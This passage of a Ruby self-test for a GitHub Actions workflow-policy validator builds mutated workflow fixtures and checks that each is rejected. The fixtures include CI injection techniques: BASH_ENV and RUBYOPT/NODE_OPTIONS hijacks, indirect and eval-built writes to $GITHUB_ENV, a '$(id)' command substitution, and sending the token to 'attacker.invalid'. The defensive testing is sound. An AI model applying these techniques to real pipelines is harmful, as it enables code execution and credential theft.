      "readiness frozen shape under a job-level BASH_ENV" =>
        [readiness_frozen, readiness_frozen.sub("    runs-on: ubuntu-latest\n", "    runs-on: ubuntu-latest\n    env:\n      BASH_ENV: ./evil.sh\n")],
      "readiness with an earlier step writing BASH_ENV to $GITHUB_ENV" =>
        [readiness_frozen, readiness_frozen.sub(%Q{          echo "ref=$ref" >> "$GITHUB_OUTPUT"\n}, %Q{          echo "ref=$ref" >> "$GITHUB_OUTPUT"\n          echo "BASH_ENV=$PWD/x.sh" >> "$GITHUB_ENV"\n})],
      "readiness with an earlier step prepending to $GITHUB_PATH" =>
        [readiness_frozen, readiness_frozen.sub(%Q{          echo "ref=$ref" >> "$GITHUB_OUTPUT"\n}, %Q{          echo "ref=$ref" >> "$GITHUB_OUTPUT"\n          echo "$PWD/bin" >> "$GITHUB_PATH"\n})],
      "readiness with an earlier step writing through an indirect expansion" =>
        [readiness_frozen, readiness_frozen.sub(%Q{          echo "ref=$ref" >> "$GITHUB_OUTPUT"\n}, %Q{          v=GITHUB_E""NV; echo "BASH_ENV=$PWD/x.sh" >> "${!v}"\n          echo "ref=$ref" >> "$GITHUB_OUTPUT"\n})],
      # Run-time-assembled env writes (hanten on step two, Phinks' red test
      # workflow_env_write_bypass_red.sh, Feitan M2-M4): each passes the
      # literal tripwire and is refused only because the pin step is frozen.
      "readiness with an earlier step finding $GITHUB_ENV through printenv" =>
        [readiness_frozen, readiness_frozen.sub(pin_out, pin_out + %Q{          f="$(printenv | sed -n "s/^GITHUB_E[N]V=//p")"; echo "BASH_ENV=$PWD/x.sh" >> "$f"\n})],
      "readiness with an earlier step naming $GITHUB_ENV through eval" =>
        [readiness_frozen, readiness_frozen.sub(pin_out, pin_out + %Q{          eval "echo BASH_ENV=$PWD/x.sh >> \\"\\$GITHUB_E""NV\\""\n})],
      "readiness with an earlier step globbing the runner's file commands" =>
        [readiness_frozen, readiness_frozen.sub(pin_out, pin_out + %Q{          for f in "$RUNNER_TEMP"/_runner_file_comm*/set_env_*; do echo "BASH_ENV=$PWD/x.sh" >> "$f"; done\n})],
      "readiness with an earlier step writing under _runner_file_commands literally" =>
        [readiness_frozen, readiness_frozen.sub(pin_out, pin_out + %Q{          echo "BASH_ENV=$PWD/x.sh" >> "$RUNNER_TEMP/_runner_file_commands/set_env_x"\n})],
      "readiness with RUBYOPT on the policy step (M5)" =>
        [readiness_frozen, readiness_frozen.sub("      - name: Enforce workflow runner policy from trusted workflow revision\n",
          "      - name: Enforce workflow runner policy from trusted workflow revision\n        env:\n          RUBYOPT: -r./x.rb\n")],
      "readiness with PATH on the bootstrap step (M10)" =>
        [readiness_frozen, readiness_frozen.sub("          PINNED_REF: ${{ steps.pin.outputs.ref }}\n",
          "          PINNED_REF: ${{ steps.pin.outputs.ref }}\n          PATH: ./bin:/usr/bin:/bin\n")],
      "readiness with an rcfile shell on the pin step (M6)" =>
        [readiness_frozen, readiness_frozen.sub("        id: pin\n        shell: bash\n", "        id: pin\n        shell: bash --rcfile ./x.sh -i {0}\n")],
      "readiness with a local action from the PR checkout (M9)" =>
        [readiness_frozen, readiness_frozen.sub("      - name: Checkout PR head (data only — nothing from here is executed)\n        uses: actions/checkout@v7\n",
          "      - name: Checkout PR head (data only — nothing from here is executed)\n        uses: ./.github/actions/x\n")],
      "readiness with a job container (M14)" =>
        [readiness_frozen, readiness_frozen.sub("    runs-on: ubuntu-latest\n", "    runs-on: ubuntu-latest\n    container: node:20\n")],
      "readiness with job services" =>
        [readiness_frozen, readiness_frozen.sub("    runs-on: ubuntu-latest\n", "    runs-on: ubuntu-latest\n    services:\n      db:\n        image: postgres\n")],
      "readiness whose bootstrap prints a PR-checkout binary (M11)" =>
        [readiness_frozen, readiness_frozen.sub(%Q{          echo "bin=$bin" >> "$GITHUB_OUTPUT"\n}, %Q{          bin=$PWD/tools/nen\n          echo "bin=$bin" >> "$GITHUB_OUTPUT"\n})],
      "readiness with continue-on-error on the pin step" =>
        [readiness_frozen, readiness_frozen.sub("        id: pin\n", "        id: pin\n        continue-on-error: true\n")],
      "readiness whose trusted checkout reads the PR head" =>
        [readiness_frozen, readiness_frozen.sub("          ref: ${{ github.event.pull_request.base.sha }}\n", "          ref: ${{ github.event.pull_request.head.sha }}\n")],
      "readiness with BASH_ENV on an earlier step" =>
        [readiness_frozen, readiness_frozen.sub(%Q{        id: pin\n}, %Q{        id: pin\n        env:\n          BASH_ENV: ./x.sh\n})],
      "readiness frozen shape under a workflow-level BASH_ENV" => [readiness_frozen, readiness_frozen.sub("\njobs:\n", "\nenv:\n  BASH_ENV: ./evil.sh\njobs:\n")],
      "readiness frozen shape binding EVENT_HEAD through a YAML alias" =>
        [readiness_frozen, readiness_frozen.sub("          GH_TOKEN: ${{ github.token }}\n          NEN:", "          GH_TOKEN: &token ${{ github.token }}\n          NEN:")
                                       .sub("          EVENT_HEAD: ${{ github.event.pull_request.head.sha }}\n", "          EVENT_HEAD: *token\n")],
      "readiness frozen shape whose verdict run is a mapping" =>
        [readiness_frozen, readiness_with.call(verdict: READINESS_FROZEN_VERDICT.merge("run" => "{ cmd: true }")).sub("        run: |\n          { cmd: true }\n", "        run: { cmd: true }\n")]
    }.each do |label, (base, text)|
      fixture_changed!(label, base, text)
      File.write(readiness, text)
      expect_rejected(label) { validate_repo(tmp) }
    end
    File.write(readiness, readiness_original)
    validate_repo(tmp, announce: false)

    # --- pr-readiness.yml: tenkai's RENDERED form (Copilot on HA-PR-#211) --
    # Built from READINESS_RENDERED_STEPS with tenkai's three placeholders
    # filled, on the checkout's own header. A process rendering is the base;
    # each fixture breaks one arm of the second admitted form.
    rendered_old = READINESS_RENDERED_STEPS.merge(READINESS_VERDICT_STEP => READINESS_FROZEN_VERDICT)
    rendered_with = lambda do |guard: "true", fallback: "false", ref: "v0.18.2", steps: rendered_old|
      fill = { "TENKAI_GUARD_REQUIRED" => guard, "TENKAI_PIN_FALLBACK_ALLOWED" => fallback, "TENKAI_FALLBACK_REF" => ref, "TENKAI_FALLBACK_SCRIPT_SHA256" => "a" * 64, "TENKAI_FALLBACK_BINARY_SHA256" => "b" * 64 }
      readiness_prefix + steps.map do |name, frozen|
        concrete = (frozen.is_a?(Array) ? frozen.first : frozen).transform_values do |value|
          value.is_a?(Hash) ? value.to_h { |key, val| [key, val.is_a?(Regexp) ? fill.fetch(key) : val] } : value
        end
        render_step(name, concrete)
      end.join("\n")
    end
    TENKAI_RENDERED_PAIRS.each do |guard, fallback|
      prepared = rendered_with.call(guard: guard, fallback: fallback, steps: READINESS_INTEGRITY_STEPS)
      File.write(readiness, prepared)
      validate_repo(tmp, announce: false)
      mixed = READINESS_RENDERED_STEPS.merge(
        "Bootstrap nen at the trusted pinned ref (checksum-verified, two steps, never a pipe)" => READINESS_INTEGRITY_BOOTSTRAP)
      File.write(readiness, rendered_with.call(guard: guard, fallback: fallback, steps: mixed))
      expect_rejected("old rendered pin cannot select the prepared bootstrap") { validate_repo(tmp) }
      mixed = READINESS_INTEGRITY_STEPS.merge(
        "Bootstrap nen at the trusted pinned ref (checksum-verified, two steps, never a pipe)" => READINESS_FROZEN_BOOTSTRAP)
      File.write(readiness, rendered_with.call(guard: guard, fallback: fallback, steps: mixed))
      expect_rejected("prepared pin cannot select the old unverified bootstrap") { validate_repo(tmp) }
    end
    rendered_process = rendered_with.call
    File.write(readiness, rendered_process)
    validate_repo(tmp, announce: false)
    rendered_next = rendered_with.call(steps: rendered_old.merge(READINESS_VERDICT_STEP => READINESS_FROZEN_VERDICT_NEXT))
    File.write(readiness, rendered_next)
    validate_repo(tmp, announce: false)
    File.write(readiness, rendered_process)

    # --- pr-readiness.yml: non-cancelling per-PR concurrency (zheref/hatsu#594 step 1) ---
    if readiness_prefix.include?("  cancel-in-progress: false\n")
      non_cancelling_prefix = readiness_prefix
      legacy_prefix = readiness_prefix.sub("  cancel-in-progress: false\n", "  cancel-in-progress: true\n")
    else
      legacy_prefix = readiness_prefix
      non_cancelling_prefix = readiness_prefix.sub("  cancel-in-progress: true\n", "  cancel-in-progress: false\n")
    end
    fail_policy("self-test: could not build non-cancelling/legacy readiness headers from readiness_prefix") if non_cancelling_prefix == legacy_prefix
    non_cancelling_frozen = non_cancelling_prefix + readiness_earlier + render_step(READINESS_VERDICT_STEP, READINESS_FROZEN_VERDICT) + "\n" + render_step(READINESS_PUBLISH_STEP, READINESS_FROZEN_PUBLISH)
    legacy_frozen = legacy_prefix + readiness_earlier + render_step(READINESS_VERDICT_STEP, READINESS_FROZEN_VERDICT) + "\n" + render_step(READINESS_PUBLISH_STEP, READINESS_FROZEN_PUBLISH)
    File.write(readiness, non_cancelling_frozen)
    validate_workflow(readiness, hatsu: true, require_non_cancelling_readiness: true)
    non_cancelling_rendered = non_cancelling_prefix + READINESS_INTEGRITY_STEPS.map do |name, frozen|
      fill = { "TENKAI_GUARD_REQUIRED" => "true", "TENKAI_PIN_FALLBACK_ALLOWED" => "false", "TENKAI_FALLBACK_REF" => "v0.18.2", "TENKAI_FALLBACK_SCRIPT_SHA256" => "a" * 64, "TENKAI_FALLBACK_BINARY_SHA256" => "b" * 64 }
      concrete = (frozen.is_a?(Array) ? frozen.first : frozen).transform_values do |value|
        value.is_a?(Hash) ? value.to_h { |key, val| [key, val.is_a?(Regexp) ? fill.fetch(key) : val] } : value
      end
      render_step(name, concrete)
    end.join("\n")
    File.write(readiness, non_cancelling_rendered)
    validate_workflow(readiness, hatsu: false, require_non_cancelling_readiness: true)
    {
      "non-cancelling readiness missing concurrency block" =>
        [non_cancelling_rendered, non_cancelling_rendered.sub(/^concurrency:\n  group: .*\n  cancel-in-progress: false\n/, "")],
      "non-cancelling readiness omitting cancel-in-progress" =>
        [non_cancelling_rendered, non_cancelling_rendered.sub("  cancel-in-progress: false\n", "")],
      "non-cancelling readiness with invalid queue: max concurrency key" =>
        [non_cancelling_rendered, non_cancelling_rendered.sub("  cancel-in-progress: false\n", "  cancel-in-progress: false\n  queue: max\n")],
      "non-cancelling readiness with shared concurrency group" =>
        [non_cancelling_rendered, non_cancelling_rendered.sub("  group: #{READINESS_CONCURRENCY_GROUP}\n", "  group: pr-readiness-shared\n")],
      "non-cancelling readiness with job-level concurrency override" =>
        [non_cancelling_rendered, non_cancelling_rendered.sub("    runs-on: ubuntu-latest\n", "    concurrency:\n      group: override\n    runs-on: ubuntu-latest\n")]
    }.each do |label, (base, text)|
      fixture_changed!(label, base, text)
      File.write(readiness, text)
      expect_rejected(label) { validate_workflow(readiness, hatsu: false, require_non_cancelling_readiness: true) }
    end
    {
      "legacy readiness with shared concurrency group" =>
        [legacy_frozen, legacy_frozen.sub("  group: #{READINESS_CONCURRENCY_GROUP}\n", "  group: pr-readiness-shared\n")],
      "legacy readiness with job-level concurrency override" =>
        [legacy_frozen, legacy_frozen.sub("    runs-on: ubuntu-latest\n", "    concurrency:\n      group: override\n    runs-on: ubuntu-latest\n")]
    }.each do |label, (base, text)|
      fixture_changed!(label, base, text)
      File.write(readiness, text)
      expect_rejected(label) { validate_workflow(readiness, hatsu: true) }
    end
    File.write(readiness, legacy_frozen)
    expect_rejected("legacy cancel-in-progress: true refused when require_non_cancelling_readiness is true") do
      validate_workflow(readiness, hatsu: true, require_non_cancelling_readiness: true)
    end
    File.write(readiness, rendered_process)
    File.write(readiness, rendered_with.call(guard: "false", fallback: "true"))
    validate_repo(tmp, announce: false)
    policy_name = "Enforce workflow runner policy from trusted workflow revision"
    pin_name = "Read the pinned nen ref from trusted nen/contract.json"
    head_name = READINESS_FROZEN_STEPS.keys[0]
    trusted_name = READINESS_FROZEN_STEPS.keys[1]
    {
      "rendered readiness with a placeholder that is not a boolean" => rendered_with.call(guard: "maybe"),
      "rendered readiness pairing a required guard with the pin fallback" => rendered_with.call(guard: "true", fallback: "true"),
      "rendered readiness pairing an optional guard with no fallback" => rendered_with.call(guard: "false", fallback: "false"),
      "rendered readiness with a fallback ref holding '..'" => rendered_with.call(ref: "v0..18"),
      "rendered readiness with a fallback ref holding a command substitution" => rendered_with.call(ref: "$(id)"),
      "rendered readiness with an extra TENKAI_ env key on the policy step" =>
        rendered_process.sub("          TENKAI_GUARD_REQUIRED: true\n", "          TENKAI_GUARD_REQUIRED: true\n          TENKAI_EXTRA: x\n"),
      "rendered readiness with RUBYOPT on the pin step" =>
        rendered_process.sub("          TENKAI_FALLBACK_REF: v0.18.2\n", "          TENKAI_FALLBACK_REF: v0.18.2\n          RUBYOPT: -r./x.rb\n"),
      "rendered checkouts with Hatsu's own policy step (a mixed form)" =>
        rendered_with.call(steps: READINESS_RENDERED_STEPS.merge(policy_name => READINESS_FROZEN_POLICY)),
      "Hatsu's checkouts with the rendered pin step (a mixed form)" =>
        readiness_frozen.sub(render_step(pin_name, READINESS_FROZEN_PIN), rendered_with.call.then { |text| text[text.index("      - name: #{pin_name}\n")...text.index("      - name: #{READINESS_FROZEN_STEPS.keys[4]}\n")] }.chomp("\n")),
      "Hatsu's head checkout with the SHA-pinned trusted checkout (a mixed form)" =>
        readiness_frozen.sub(render_step(trusted_name, READINESS_FROZEN_TRUSTED_CHECKOUT), render_step(trusted_name, READINESS_RENDERED_TRUSTED_CHECKOUT)),
      # Caught ONLY by whole-form selection: per step, each of these steps
      # alone is one of the two admitted forms.
      "the rendered head checkout with Hatsu's trusted checkout (a mixed form)" =>
        rendered_with.call(steps: READINESS_RENDERED_STEPS.merge(trusted_name => READINESS_FROZEN_TRUSTED_CHECKOUT)),
      # Caught ONLY by the exact env key set: GH_TOKEN is on every allowlist.
      "rendered readiness with GH_TOKEN on the policy step" =>
        rendered_process.sub("          TENKAI_GUARD_REQUIRED: true\n", "          TENKAI_GUARD_REQUIRED: true\n          GH_TOKEN: ${{ github.token }}\n"),
      "rendered readiness whose policy run is off by one byte" =>
        rendered_with.call(steps: READINESS_RENDERED_STEPS.merge(policy_name => READINESS_RENDERED_POLICY.merge("run" => READINESS_RENDERED_POLICY["run"].sub("exit 1", "exit 0")))),
      "rendered readiness whose head checkout reads the base" =>
        rendered_process.sub("        uses: #{READINESS_RENDERED_CHECKOUT}\n        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n",
          "        uses: #{READINESS_RENDERED_CHECKOUT}\n        with:\n          ref: ${{ github.event.pull_request.base.sha }}\n")
    }.each do |label, text|
      fixture_changed!(label, rendered_process, text)
      fixture_changed!(label, readiness_frozen, text)
      File.write(readiness, text)
      expect_rejected(label) { validate_repo(tmp) }
    end
    # The SHA-pinned checkout is admitted in pr-readiness.yml ONLY.
    plugin_before = File.read(plugin)
    File.write(readiness, readiness_original)
    hostile.call("plugin-bump-check with the SHA-pinned checkout only pr-readiness.yml admits", plugin, plugin_before,
                 "uses: actions/checkout@v7\n", "uses: #{READINESS_RENDERED_CHECKOUT}\n", step: head_step)
    hostile.call("plugin-bump-check with a TENKAI_ env key only pr-readiness.yml admits", plugin, plugin_before,
                 "      - name: #{policy_step}\n", "      - name: #{policy_step}\n        env:\n          TENKAI_GUARD_REQUIRED: true\n", step: policy_step)
    File.write(plugin, plugin_before)
    # The TEMPLATE ITSELF, rendered the way tenkai renders it for each role,
    # where the root carries it (Hatsu): the constants above and the shipped
    # template cannot drift apart without this failing.
    template = File.join(root, "templates/pr-readiness.yml")
    if File.file?(template)
      template_source = File.read(template)
      TENKAI_RENDERED_PAIRS.each do |guard, fallback|
        text = template_source
                   .gsub("@@REPO_SLUG@@", "zheref/hatsu").gsub("@@RUNS_ON@@", HOSTED_RUNNER)
                   .gsub("@@RUNNER_REASON@@", "self-test").gsub("@@GUARD_REQUIRED@@", guard)
                   .gsub("@@PIN_FALLBACK_ALLOWED@@", fallback).gsub("@@NEN_REF@@", "v0.18.2")
                   .gsub("@@NEN_SCRIPT_SHA256@@", "a" * 64).gsub("@@NEN_BINARY_SHA256@@", "b" * 64)
        fail_policy("self-test: templates/pr-readiness.yml carries a placeholder this self-test does not fill") if text.include?("@@")
        template_root = mapping(Psych.parse(text)&.root, "templates/pr-readiness.yml")
        template_concurrency = mapping(template_root["concurrency"], "templates/pr-readiness.yml concurrency")
        File.write(readiness, text)
        validate_repo(tmp, announce: false)
        if scalar(template_concurrency["cancel-in-progress"]) == "false"
          validate_workflow(readiness, hatsu: false, require_non_cancelling_readiness: true)
        end
      end
    end
    File.write(readiness, readiness_original)
    validate_repo(tmp, announce: false)

    # --- the exact allowlists, on the workflows that are not frozen whole ---
    # plugin-bump-check.yml and surface-mirror-check.yml keep their pattern
    # checks; these fixtures pin the job/step key, `uses:`, `shell:` and env
    # allowlists that hold an earlier step back from the guard's own run. Each
    # case is [label, from, to, step], applied through fixture_sub.
    trusted_step = "Checkout guard code from the trusted workflow revision"
    {
      plugin => [
        ["plugin-bump-check job with a container", "    runs-on: ubuntu-latest\n", "    runs-on: ubuntu-latest\n    container: node:20\n", nil],
        ["plugin-bump-check step with RUBYOPT", "      - name: #{policy_step}\n", "      - name: #{policy_step}\n        env:\n          RUBYOPT: -r./x.rb\n", policy_step],
        ["plugin-bump-check step with an rcfile shell", /(      - name: Plugin-bump guard check\n(?:        #.*\n)*)        shell: bash\n/,
         ->(match) { "#{match[1]}        shell: bash --rcfile ./x.sh -i {0}\n" }, guard_step],
        ["plugin-bump-check step with continue-on-error", "      - name: #{guard_step}\n", "      - name: #{guard_step}\n        continue-on-error: true\n", guard_step],
        ["plugin-bump-check step with a local action", "      - name: #{head_step}\n        uses: actions/checkout@v7\n",
         "      - name: #{head_step}\n        uses: ./.github/actions/x\n", head_step],
        # Still an actions/checkout, still persist-credentials: false, still the
        # trusted ref -- only the admitted-uses list refuses a moved pin.
        ["plugin-bump-check trusted checkout at a floating ref", /(      - name: #{trusted_step}\n(?:        #.*\n)*)        uses: actions\/checkout@v7\n/,
         ->(match) { "#{match[1]}        uses: actions/checkout@main\n" }, trusted_step]
      ],
      surface => [
        ["surface-mirror-check step with PATH in its env", "          PINNED_REF: ${{ steps.pin.outputs.ref }}\n",
         "          PINNED_REF: ${{ steps.pin.outputs.ref }}\n          PATH: ./bin:/usr/bin:/bin\n",
         "Bootstrap nen at the trusted pinned ref (checksum-verified, two steps, never a pipe)"],
        ["surface-mirror-check job with services", "    runs-on: ubuntu-latest\n", "    runs-on: ubuntu-latest\n    services:\n      db:\n        image: postgres\n", nil]
      ]
    }.each do |file, cases|
      before = File.read(file)
      cases.each { |label, from, to, step| hostile.call(label, file, before, from, to, step: step) }
      File.write(file, before)
    end
    validate_repo(tmp, announce: false)

    # --- surface-mirror-regenerate.yml: the builder pipeline, OPTIONAL ------
    # BUILDER_WORKFLOWS keeps its presence optional at the validator's own
    # rule. Where it lives on disk is SHAPE-DEPENDENT and not asserted here:
    # before the two-step landing's follow-up PR installs it, it ships at
    # `templates/surface-mirror-regenerate.yml`; once installed it ships at
    # `.github/workflows/surface-mirror-regenerate.yml` (docs/GATE-
    # CONFIGURATION.md, zheref/hatsu#93 follow-up) and is already present in
    # `tmp` from the glob-copy at the top of this function, so the plain
    # `validate_repo(tmp)` call there already proved the PRESENT case passes
    # for that shape. Either way, this reads it from wherever it actually
    # lives in the live root so every negative fixture below has an
    # `original` to restore between mutations.
    installed_regenerate_source = File.join(root, ".github/workflows/surface-mirror-regenerate.yml")
    templated_regenerate_source = File.join(root, "templates/surface-mirror-regenerate.yml")
    regenerate_source = File.exist?(installed_regenerate_source) ? installed_regenerate_source : templated_regenerate_source
    regenerate = File.join(tmp, ".github/workflows/surface-mirror-regenerate.yml")
    FileUtils.cp(regenerate_source, regenerate)
    sync_builder.call(workflows)
    regenerate_original = File.read(regenerate)
    validate_repo(tmp, announce: false)
    guard_path_pattern = /^( +)- ['"]?#{Regexp.escape(REGENERATE_GUARD_PATH.delete_suffix(".yml"))}(?:-pr)?\.yml['"]?$/
    fail_policy("self-test: missing guard path in the regenerate filter") unless regenerate_original.match?(guard_path_pattern)
    File.write(regenerate, regenerate_original.sub(REGENERATE_GUARD_PATH, REGENERATE_RENAMED_GUARD_PATH))
    expect_rejected("regenerate filter misses the installed guard", /push paths changed/) { validate_repo(tmp, announce: false) }
    both_guard_paths = regenerate_original.sub(guard_path_pattern, "\\1- #{REGENERATE_GUARD_PATH}\n\\1- #{REGENERATE_RENAMED_GUARD_PATH}")
    File.write(regenerate, both_guard_paths)
    expect_rejected("regenerate path filter names both guard paths", /push paths changed/) { validate_repo(tmp, announce: false) }
    File.write(regenerate, regenerate_original)

    # #209 step two: the shared script is installed and the old in-workflow
    # argument loop must no longer be an admitted builder form.
    script_form = regenerate_original
    hostile.call("regenerate script form running another checkout script", regenerate, script_form,
                 "bash scripts/surface_mirror_regenerate.sh \"$PWD\"", "bash scripts/other.sh \"$PWD\"", step: "Regenerate every surface")
    hostile.call("regenerate script form with a checkout-supplied nen binary", regenerate, script_form,
                 "NEN_BIN: ${{ steps.nen.outputs.bin }}", "NEN_BIN: ./bin/nen", step: "Regenerate every surface")
    hostile.call("regenerate script form retaining the checkout write credential", regenerate, script_form,
                 "persist-credentials: false", "persist-credentials: true", step: "Checkout main")
    old_start = regenerate_original.index("      - name: Regenerate every surface\n")
    old_end = regenerate_original.index("      - name: Detect drift\n", old_start || 0)
    fail_policy("self-test: regenerate builder lacks the script step") unless old_start && old_end
    old_form = regenerate_original[0...old_start] +
      render_step("Read the plugin stamp", REGENERATE_FROZEN_STEPS.fetch("Read the plugin stamp")) + "\n" +
      render_step("Regenerate every surface", REGENERATE_FROZEN_STEPS.fetch("Regenerate every surface")) + "\n" +
      regenerate_original[old_end..]
    File.write(regenerate, old_form)
    expect_rejected("old mirror builder loop after the shared script landed") { validate_repo(tmp) }
    File.write(regenerate, regenerate_original)

    expect_rejected("an entirely undeclared workflow file") do
      extra_unknown = File.join(tmp, ".github/workflows/unknown-builder.yml")
      File.write(extra_unknown, regenerate_original)
      begin
        validate_repo(tmp)
      ensure
        FileUtils.rm(extra_unknown)
      end
    end

    pr_step = "Open a pull request with the regenerated mirrors"
    hostile.call("regenerate workflow cancels in progress — a mid-run cancel risks a half-written surfaces/ tree", regenerate, regenerate_original,
                 "group: surface-mirror-regenerate-${{ github.ref }}", "group: surface-mirror-regenerate-${{ github.ref }}\n  cancel-in-progress: true")
    hostile.call("regenerate job missing timeout-minutes", regenerate, regenerate_original, /^    timeout-minutes: \d+\n/, "")
    hostile.call("regenerate PR step pinned by a mutable tag instead of a full commit SHA", regenerate, regenerate_original,
                 /uses: peter-evans\/create-pull-request@[0-9a-f]{40} # v7\.0\.11/, "uses: peter-evans/create-pull-request@v7", step: pr_step)
    hostile.call("regenerate PR step targets main directly", regenerate, regenerate_original,
                 "branch: bot/surface-mirror-regenerate", "branch: main", step: pr_step)
    hostile.call("regenerate job carries an if guard that does not exist on push/workflow_dispatch", regenerate, regenerate_original,
                 "jobs:\n  regenerate:\n", "jobs:\n  regenerate:\n    if: ${{ true }}\n")
    main_checkout = regenerate_original[/^        uses: actions\/checkout@.*$/]
    hostile.call("regenerate workflow pushes directly with git instead of only opening a PR", regenerate, regenerate_original,
                 %Q{      - name: Checkout main\n#{main_checkout}\n        with:\n          ref: main\n          persist-credentials: false\n},
                 %Q{      - name: Checkout main\n#{main_checkout}\n        with:\n          ref: main\n          persist-credentials: false\n\n      - name: Push straight to main\n        shell: bash\n        run: |\n          git push origin HEAD:main\n},
                 step: "Push straight to main")

    # The shape since step two (zheref/hatsu#165): one cleanup step after the PR
    # step, naming the toggle and deleting only bot/surface-mirror-regenerate,
    # and only when the PR step itself failed.
    pr_line = "      - name: Open a pull request with the regenerated mirrors\n"
    fail_policy("self-test: regenerate has no pull request step") unless regenerate_original.include?(pr_line)
    # The OLD shape is rebuilt first (Copilot on #193): the cleanup step (the
    # last step) and the PR step's id are taken off. Since step two it is
    # REFUSED, and every fixture below builds on it again, so none can inherit
    # a second id or a second cleanup from the checkout.
    cleanup_at = regenerate_original.index("      - name: #{REGENERATE_CLEANUP_STEP}\n")
    regenerate_current = (cleanup_at ? regenerate_original[0...cleanup_at].rstrip + "\n" : regenerate_original)
                           .sub(pr_line + "        id: cpr\n", pr_line)
    if regenerate_current.include?(REGENERATE_CLEANUP_STEP) || regenerate_current.include?("        id: cpr\n")
      fail_policy("self-test: could not reduce surface-mirror-regenerate.yml to its current shape")
    end
    File.write(regenerate, regenerate_current)
    expect_rejected("regenerate in its old shape, without id: cpr and the cleanup step") { validate_repo(tmp) }
    regenerate_with_id = regenerate_current.sub(pr_line, pr_line + "        id: cpr\n")
    regenerate_with = ->(cleanup) { regenerate_with_id.rstrip + "\n\n" + render_step(REGENERATE_CLEANUP_STEP, cleanup) }
    regenerate_next = regenerate_with.call(REGENERATE_CLEANUP)
    File.write(regenerate, regenerate_next)
    validate_repo(tmp, announce: false)
    # Quoting an env value changes the YAML, not the value: still the frozen form.
    File.write(regenerate, regenerate_next.sub("          GH_TOKEN: ${{ github.token }}\n          REPO: ${{ github.repository }}\n",
                                               %Q{          GH_TOKEN: "${{ github.token }}"\n          REPO: '${{ github.repository }}'\n}))
    validate_repo(tmp, announce: false)
    ok_run = REGENERATE_CLEANUP.fetch("run")
    cleanup_env = REGENERATE_CLEANUP.fetch("env")
    with_cleanup_run = ->(run) { regenerate_with.call(REGENERATE_CLEANUP.merge("run" => run)) }
    with_cleanup = ->(changes) { regenerate_with.call(REGENERATE_CLEANUP.merge(changes)) }
    # Each bypass hanten proved against the substring check (Feitan G1-G5,
    # Nobunaga H2, N20-N26), plus the frozen condition, env, shell and the PR
    # step's id. Each carries its base, as the readiness fixtures do.
    {
      "regenerate cleanup step deletes a ref other than bot/surface-mirror-regenerate" =>
        with_cleanup_run.call(ok_run.sub("git/refs/heads/bot/surface-mirror-regenerate", "git/refs/heads/main")),
      "regenerate cleanup step runs on success too" => with_cleanup.call("if" => "always()"),
      "regenerate cleanup step keyed on drift instead of the PR step's outcome" =>
        with_cleanup.call("if" => "failure() && steps.drift.outputs.dirty == 'true'"),
      "regenerate cleanup step that swallows a failed delete with || true" =>
        with_cleanup_run.call(ok_run.sub(%Q{|| echo "::error::could not delete bot/surface-mirror-regenerate; delete it by hand"}, "|| true")),
      "regenerate cleanup step that names the toggle only when the delete fails" =>
        with_cleanup_run.call(ok_run.lines.last),
      "regenerate cleanup step that also writes main through the contents API" =>
        with_cleanup_run.call(ok_run + %Q{\ngh api -X PUT "repos/${REPO}/contents/README.md" -f branch=main -f message=x -f content=PLACEHOLDER}),
      "regenerate cleanup step deleting main through an env-assembled ref" =>
        with_cleanup.call("env" => cleanup_env.merge("KIND" => "refs"), "run" => ok_run + %Q{\ngh api -X DELETE "repos/${REPO}/git/${KIND}/heads/main"}),
      "regenerate cleanup step interpolating the head commit message" =>
        with_cleanup_run.call(%Q{echo "${{ github.event.head_commit.message }}"\n} + ok_run),
      "regenerate cleanup step with DELETE only in a comment and a PATCH of the bot ref" =>
        with_cleanup_run.call(%Q{# -X DELETE\ngh api -X PATCH "repos/${REPO}/git/refs/heads/bot/surface-mirror-regenerate" -f sha=PLACEHOLDER -F force=true}),
      "regenerate cleanup step sending the token to another host" =>
        with_cleanup.call("env" => cleanup_env.merge("GH_HOST" => "attacker.invalid", "GH_ENTERPRISE_TOKEN" => "${{ github.token }}")),
      "regenerate cleanup step that is a uses step" =>
        regenerate_with.call(REGENERATE_CLEANUP.reject { |key, _| %w[shell run].include?(key) }.merge("uses" => "actions/github-script@v7")),
      "regenerate cleanup step under shell: sh" => with_cleanup.call("shell" => "sh"),
      "regenerate cleanup step with continue-on-error (N21)" => with_cleanup.call("continue-on-error" => "true"),
      "regenerate cleanup step with an id" => with_cleanup.call("id" => "cleanup"),
      "regenerate cleanup step with working-directory (N20)" => with_cleanup.call("working-directory" => "/tmp"),
      "regenerate cleanup step twice (N26)" => regenerate_next + "\n" + render_step(REGENERATE_CLEANUP_STEP, REGENERATE_CLEANUP),
      "regenerate cleanup step while the pull request step has no id: cpr" =>
        regenerate_current.rstrip + "\n\n" + render_step(REGENERATE_CLEANUP_STEP, REGENERATE_CLEANUP)
    }.each do |label, text|
      fixture_changed!(label, regenerate_next, text)
      File.write(regenerate, text)
      expect_rejected(label) { validate_repo(tmp) }
    end
    # The same refusals reached by editing the workflow's own text, each
    # [label, from, to, step] through fixture_sub (zheref/hatsu#136).
    [
      ["regenerate cleanup step with its two lines folded into one (N22)", "        run: |\n", "        run: >-\n", REGENERATE_CLEANUP_STEP],
      ["regenerate cleanup step with a merge key in its env (N24)", "          REPO: ${{ github.repository }}\n        shell: bash",
       "          REPO: ${{ github.repository }}\n          <<: {GH_HOST: attacker.invalid}\n        shell: bash", REGENERATE_CLEANUP_STEP],
      ["regenerate cleanup step behind a pull request step with continue-on-error (N25)", "        id: cpr\n", "        id: cpr\n        continue-on-error: true\n", pr_step],
      ["regenerate cleanup step under a job-level BASH_ENV", "    runs-on: ubuntu-latest\n", "    runs-on: ubuntu-latest\n    env:\n      BASH_ENV: ./evil.sh\n", nil],
      ["regenerate cleanup step under a workflow-level BASH_ENV", "\njobs:\n", "\nenv:\n  BASH_ENV: ./evil.sh\njobs:\n", nil],
      ["regenerate with ENV set on an earlier step", %Q{        id: pin\n}, %Q{        id: pin\n        env:\n          ENV: ./x.sh\n}, "Read the pinned nen ref from nen/contract.json"],
      ["regenerate job with a container", "    runs-on: ubuntu-latest\n", "    runs-on: ubuntu-latest\n    container: node:20\n", nil],
      ["regenerate step with NODE_OPTIONS in its env", "          NEN_BIN: ${{ steps.nen.outputs.bin }}\n",
       "          NEN_BIN: ${{ steps.nen.outputs.bin }}\n          NODE_OPTIONS: --require ./x.js\n", "Verify the regenerated tree passes its own drift check"]
    ].each { |label, from, to, step| hostile.call(label, regenerate, regenerate_next, from, to, step: step) }

    # --- every builder step but the pull request step, frozen (zheref/hatsu#190)
